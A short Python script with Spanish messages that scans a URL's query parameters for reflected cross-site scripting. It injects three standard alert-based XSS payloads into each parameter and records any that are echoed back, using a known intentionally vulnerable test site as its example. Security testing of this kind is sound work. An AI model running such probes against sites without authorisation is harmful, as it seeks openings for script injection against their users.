import requests
import json
from urllib.parse import urlparse, parse_qs, urlencode
from utils import es_falso_positivo


payloads = ['<script>alert("XSS")</script>', '" onmouseover="alert(1)"', "'><img src=x onerror=alert(1)>"]

def probar_xss(url):
    print(f"[+] Probando XSS en: {url}")
    parsed = urlparse(url)
    query = parse_qs(parsed.query)

    resultados = []

    for param in query:
        for payload in payloads:
            nueva_query = query.copy()
            nueva_query[param] = payload
            nueva_url = f"{parsed.scheme}://{parsed.netloc}{parsed.path}?{urlencode(nueva_query, doseq=True)}"
            try:
                r = requests.get(nueva_url)
                if payload in r.text:
                    print(f"  [!] Posible XSS detectado con payload '{payload}' en parámetro '{param}'")
                    resultados.append({
                        "parametro": param,
                        "payload": payload,
                        "respuesta": r.text[:200]
                    })
            except Exception as e:
                print(f"  [x] Error al probar {nueva_url}: {e}")
    
    return resultados

def main():
    url = input("Ingresa la URL vulnerable con parámetros (ej: http://testphp.vulnweb.com/search.php?query=test): ").strip()
    resultados = probar_xss(url)

    with open("logs/xss_resultados.json", "w") as f:
        json.dump(resultados, f, indent=4)

    print("[+] Pruebas XSS completadas. Resultados guardados en logs/xss_resultados.json")

if __name__ == "__main__":
    main()
